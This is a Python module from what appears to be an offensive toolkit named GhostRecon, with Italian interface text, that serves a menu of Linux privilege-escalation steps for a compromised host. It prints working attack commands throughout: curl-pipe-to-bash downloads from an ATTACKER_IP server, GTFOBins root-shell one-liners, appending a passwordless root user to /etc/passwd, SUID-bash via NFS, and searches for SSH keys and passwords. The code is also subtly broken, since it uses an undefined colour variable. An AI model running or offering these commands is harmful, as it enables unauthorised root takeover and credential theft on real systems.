# -*- coding: utf-8 -*-
"""
privesc.py — GhostRecon
Linux privilege escalation: linpeas, pspy, SUID, sudo, crontab, capabilities.
"""

from pathlib import Path
from modules.output.ui import (
    section, info, ok, warn, err, found, tip, print_module_banner,
    print_menu, ask_choice, ask_string, ask_yes_no, pause,
    C, Y, G, R, M, W, BOLD, RST, DIM
)
from modules.output.utils import run, run_live, save_output, tool_ok, now_ts


def menu_privesc(session, jobs=None):
    target_ip = session.active_ip
    out_dir   = session.out_dir
    db        = session.db

    print_module_banner(
        "PRIVILEGE ESCALATION — LINUX",
        f"GhostRecon · target: {target_ip}",
        color=R
    )

    tip("Tutti i comandi seguenti vanno eseguiti SULL'host compromesso.")
    tip("Copia i comandi o usa upload tramite la tua shell.")

    opts = [
        ("linpeas.sh",           "Script automatico privesc Linux",          ""),
        ("pspy",                 "Monitor processi senza root",               ""),
        ("SUID/SGID finder",     "Trova binari SUID/SGID exploitabili",      ""),
        ("sudo -l checker",      "Analisi permessi sudo",                    ""),
        ("Crontab enum",         "Cron jobs di root/altri utenti",           ""),
        ("Capabilities",         "Trova binari con capabilities pericolose", "new"),
        ("Writable paths",       "Cartelle/file scrivibili da non-root",     ""),
        ("NFS no_root_squash",   "Controlla export NFS sfruttabili",         ""),
        ("Kernel exploit check", "Versione kernel vs CVE noti",              "new"),
        ("Weak file permissions","Controlla file con permessi deboli",       ""),
        ("GTFOBins lookup",      "Ricerca GTFOBins per un binario",          "new"),
        ("linpeas serve + curl", "Serve linpeas via HTTP e scarica da target","new"),
    ]

    while True:
        print_menu("PRIVESC LINUX", opts, back=True)
        choice = ask_choice("Selezione", len(opts))
        if choice == 0:
            break
        elif choice == 1:
            _linpeas(target_ip, out_dir, db)
        elif choice == 2:
            _pspy_tips(target_ip)
        elif choice == 3:
            _suid_finder()
        elif choice == 4:
            _sudo_check()
        elif choice == 5:
            _crontab_enum()
        elif choice == 6:
            _capabilities()
        elif choice == 7:
            _writable_paths()
        elif choice == 8:
            _nfs_no_root_squash()
        elif choice == 9:
            _kernel_exploit_check()
        elif choice == 10:
            _weak_permissions()
        elif choice == 11:
            _gtfobins_lookup()
        elif choice == 12:
            _serve_linpeas(out_dir)
        pause()


def _cmd_block(cmds: list):
    """Stampa blocco di comandi copiabili."""
    print(f"\n  {DIM}{'─'*60}{RST}")
    for cmd in cmds:
        print(f"  {Y}>{RST} {cmd}")
    print(f"  {DIM}{'─'*60}{RST}\n")


def _linpeas(target_ip, out_dir, db):
    section("linpeas.sh — Linux Privilege Escalation")
    info("Metodi di trasferimento linpeas:")
    methods = [
        f"curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh",
        f"wget -q https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh -O /tmp/linpeas.sh && chmod +x /tmp/linpeas.sh && /tmp/linpeas.sh",
        f"# Via HTTP server attaccante:\ncurl http://ATTACKER_IP:8000/linpeas.sh | bash",
    ]
    for m in methods:
        _cmd_block([m])

    tip("Output redirect: ./linpeas.sh | tee /tmp/linpeas_out.txt")
    tip("Sezioni chiave da cercare: ╔══════════╣, SUID, sudo, cron, writable")

    # Se ha accesso SSH, può eseguire direttamente
    if ask_yes_no("Hai accesso SSH al target? Eseguire linpeas remotamente?", default=False):
        user = ask_string("Username SSH")
        key  = ask_string("Chiave SSH o password (enter per password)", allow_empty=True)
        ssh_opts = f"-i {key}" if key and Path(key).exists() else ""
        cmd = f"ssh {ssh_opts} {user}@{target_ip} 'curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | bash' 2>&1 | tee {out_dir}/linpeas_output.txt"
        info(f"Esecuzione remota linpeas su {target_ip}...")
        run_live(cmd, timeout=600)
        if db:
            db.log_action("privesc", "linpeas_remote", target_ip, target_ip)


def _pspy_tips(target_ip):
    section("pspy — Process Monitor (no root)")
    _cmd_block([
        "# Download pspy64 sull'host:",
        "wget https://github.com/DominicBreuker/pspy/releases/latest/download/pspy64 -O /tmp/pspy64",
        "chmod +x /tmp/pspy64",
        "/tmp/pspy64 -pf -i 1000   # mostra file + processi ogni 1 sec",
        "",
        "# Oppure pspy32 per sistemi 32-bit",
        "wget https://github.com/DominicBreuker/pspy/releases/latest/download/pspy32 -O /tmp/pspy32",
    ])
    tip("Cerca processi root eseguiti periodicamente (cron jobs!)")
    tip("Presta attenzione a script in cartelle scrivibili eseguiti da root")


def _suid_finder():
    section("SUID / SGID Finder")
    cmds = [
        "find / -perm -u=s -type f 2>/dev/null | tee /tmp/suid_files.txt",
        "find / -perm -g=s -type f 2>/dev/null | tee /tmp/sgid_files.txt",
        "find / \\( -perm -4000 -o -perm -2000 \\) -type f 2>/dev/null",
    ]
    print(f"\n  {B}Comandi SUID/SGID da eseguire sull'host:{RST}")
    for c in cmds:
        print(f"  {Y}>{RST} {c}")

    print(f"\n  {B}SUID binari GTFOBins noti (exploit comune):{RST}")
    dangerous_suid = [
        ("bash",      "bash -p → shell root"),
        ("python*",   "python -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")'"),
        ("perl",      "perl -e 'exec \"/bin/sh\"'"),
        ("find",      "find . -exec /bin/sh \\; -quit"),
        ("vim",       ":!/bin/sh"),
        ("nmap",      "--interactive → !sh"),
        ("cp",        "copia /etc/passwd modificato"),
        ("dd",        "dd input=/etc/passwd → lettura root files"),
        ("env",       "env /bin/sh -p"),
        ("strace",    "strace -o /dev/null /bin/sh"),
        ("tee",       "echo 'root2::0:0:::/bin/bash' | tee -a /etc/passwd"),
    ]
    for binary, exploit in dangerous_suid:
        print(f"  {R}[!]{RST} {Y}{binary:<12}{RST} → {DIM}{exploit}{RST}")


def _sudo_check():
    section("sudo -l Analysis")
    print(f"\n  {B}Comandi da eseguire sull'host:{RST}")
    _cmd_block(["sudo -l", "sudo -V", "cat /etc/sudoers 2>/dev/null"])

    print(f"  {B}Exploit pattern comuni sudo:{RST}\n")
    sudo_patterns = [
        ("(ALL:ALL) NOPASSWD: ALL",        "sudo su o sudo /bin/bash → root diretto"),
        ("NOPASSWD: /bin/vi",              "sudo vi → :!/bin/sh"),
        ("NOPASSWD: /usr/bin/python*",     "sudo python -c 'import os; os.system(\"/bin/bash\")'"),
        ("NOPASSWD: /bin/find",            "sudo find / -exec /bin/bash \\; -quit"),
        ("NOPASSWD: /usr/bin/apt",         "sudo apt changelog apt → !/bin/bash"),
        ("env_keep+=LD_PRELOAD",           "Creare .so malevola con __attribute__((constructor))"),
        ("NOPASSWD: /bin/tar",             "sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh"),
        ("NOPASSWD: /bin/zip",             "sudo zip /tmp/x.zip /tmp -T --unzip-command='sh -c /bin/bash'"),
        ("NOPASSWD: /usr/bin/less",        "sudo less /etc/profile → !/bin/sh"),
    ]
    for pattern, exploit in sudo_patterns:
        print(f"  {Y}{pattern:<40}{RST}")
        print(f"    {DIM}→ {exploit}{RST}\n")


def _crontab_enum():
    section("Crontab Enumeration")
    _cmd_block([
        "crontab -l 2>/dev/null",
        "cat /etc/crontab 2>/dev/null",
        "ls -la /etc/cron.* 2>/dev/null",
        "cat /etc/cron.d/* 2>/dev/null",
        "find /var/spool/cron -type f 2>/dev/null",
        "systemctl list-timers --all 2>/dev/null",
    ])
    tip("Cerca script in /etc/cron.* scrivibili dal tuo utente")
    tip("Se lo script è scrivibile, aggiungi: chmod +s /bin/bash o reverse shell")


def _capabilities():
    section("Linux Capabilities")
    _cmd_block([
        "getcap -r / 2>/dev/null | tee /tmp/capabilities.txt",
    ])
    print(f"\n  {B}Capabilities pericolose:{RST}\n")
    dangerous_caps = [
        ("cap_setuid",     "python3 -c 'import os; os.setuid(0); os.system(\"/bin/bash\")'"),
        ("cap_net_raw",    "Packet sniffing senza root"),
        ("cap_sys_admin",  "Quasi equivalente a root"),
        ("cap_dac_read_search", "Lettura qualsiasi file (es. /etc/shadow)"),
        ("cap_chown",      "Cambio ownership → chown root:root /bin/bash"),
    ]
    for cap, exploit in dangerous_caps:
        print(f"  {R}[!]{RST} {Y}{cap:<25}{RST} {DIM}{exploit}{RST}")


def _writable_paths():
    section("Writable Paths / Files")
    _cmd_block([
        "find / -writable -type f 2>/dev/null | grep -v proc | grep -v sys",
        "find / -writable -type d 2>/dev/null | grep -v proc | grep -v sys",
        "find / -writable -name '*.sh' 2>/dev/null",
        "find / -writable -name '*.py' 2>/dev/null",
    ])
    tip("Particolare attenzione a: /etc/passwd, /etc/cron.d/, script in PATH")


def _nfs_no_root_squash():
    section("NFS no_root_squash Exploit")
    _cmd_block([
        "cat /etc/exports",
        "showmount -e localhost",
    ])
    print(f"\n  {B}Exploit se no_root_squash presente:{RST}")
    print(f"  {DIM}# Sul tuo host (root):{RST}")
    _cmd_block([
        "mount -t nfs TARGET_IP:/shared /mnt/nfs_tmp",
        "cp /bin/bash /mnt/nfs_tmp/bash_suid",
        "chmod +s /mnt/nfs_tmp/bash_suid",
        "# Sul target:",
        "/shared/bash_suid -p   # → root shell",
    ])


def _kernel_exploit_check():
    section("Kernel Exploit Check")
    _cmd_block([
        "uname -a",
        "cat /proc/version",
        "cat /etc/os-release",
    ])
    print(f"\n  {B}Tool automatici di ricerca exploit kernel:{RST}")
    _cmd_block([
        "# linux-exploit-suggester (su host):",
        "curl -sL https://raw.githubusercontent.com/The-Z-Labs/linux-exploit-suggester/master/linux-exploit-suggester.sh | bash",
        "",
        "# linpeas include anche kernel check",
        "",
        "# searchsploit dal tuo host:",
        "searchsploit linux kernel $(uname -r | cut -d- -f1)",
    ])
    print(f"\n  {B}CVE kernel famosi:{RST}")
    cves = [
        ("CVE-2021-4034", "PwnKit — pkexec polkit LPE (universale)"),
        ("CVE-2021-3493", "Ubuntu overlayfs LPE"),
        ("CVE-2022-0847", "Dirty Pipe — Linux kernel 5.8-5.16"),
        ("CVE-2016-5195", "Dirty COW — kernel < 4.8.3"),
        ("CVE-2019-13272", "PTRACE_TRACEME — kernel < 5.1.17"),
        ("CVE-2023-0386",  "OverlayFS — kernel < 6.2"),
    ]
    for cve, desc in cves:
        print(f"  {Y}{cve:<20}{RST} {desc}")


def _weak_permissions():
    section("Weak File Permissions")
    _cmd_block([
        "ls -la /etc/passwd /etc/shadow /etc/sudoers 2>/dev/null",
        "find /home -name '.ssh' -type d 2>/dev/null",
        "find /home -name 'id_rsa' -o -name '*.pem' -o -name '*.key' 2>/dev/null",
        "find / -name '*.conf' -readable 2>/dev/null | head -20",
        "find / -name '*.bak' -o -name '*.old' -o -name '*.backup' 2>/dev/null | head -20",
        "env | grep -i pass",
        "cat ~/.bash_history 2>/dev/null | grep -i pass",
        "find / -name '.env' -readable 2>/dev/null",
    ])


def _gtfobins_lookup():
    section("GTFOBins — Binary Exploit Lookup")
    binary = ask_string("Nome binario da cercare (es. vim, python3, tar)")
    url = f"https://gtfobins.github.io/gtfobins/{binary}/"
    print(f"\n  {B}GTFOBins URL:{RST} {C}{url}{RST}")
    tip(f"Cerca anche: shell, sudo, suid, capabilities, file-read, file-write")

    # Tenta fetch (potrebbe non funzionare offline)
    try:
        import urllib.request
        with urllib.request.urlopen(url, timeout=5) as resp:
            content = resp.read().decode(errors="replace")
        # Estrai testo essenziale
        import re
        code_blocks = re.findall(r'<code>(.*?)</code>', content, re.DOTALL)
        if code_blocks:
            found(f"Comandi trovati per {binary}:")
            for i, block in enumerate(code_blocks[:5], 1):
                clean = re.sub(r'<[^>]+>', '', block).strip()
                if clean:
                    print(f"  {Y}[{i}]{RST} {DIM}{clean[:120]}{RST}")
    except Exception:
        tip("Nessuna connessione — consulta manualmente: https://gtfobins.github.io")


def _serve_linpeas(out_dir):
    section("Serve linpeas via HTTP")
    import socket
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        attacker_ip = s.getsockname()[0]
        s.close()
    except Exception:
        attacker_ip = "ATTACKER_IP"

    linpeas_url = "https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh"
    tip("Scarica linpeas.sh prima: wget " + linpeas_url)

    print(f"\n  {B}Avvia HTTP server nella tua directory:{RST}")
    _cmd_block([
        f"cd {out_dir}",
        "python3 -m http.server 8000",
    ])
    print(f"\n  {B}Sul target ({attacker_ip} = tuo IP):{RST}")
    _cmd_block([
        f"curl -sL http://{attacker_ip}:8000/linpeas.sh | bash",
        f"# oppure:",
        f"wget -q http://{attacker_ip}:8000/linpeas.sh -O /tmp/lp.sh && bash /tmp/lp.sh",
    ])


# Import mancante
from modules.output.ui import R
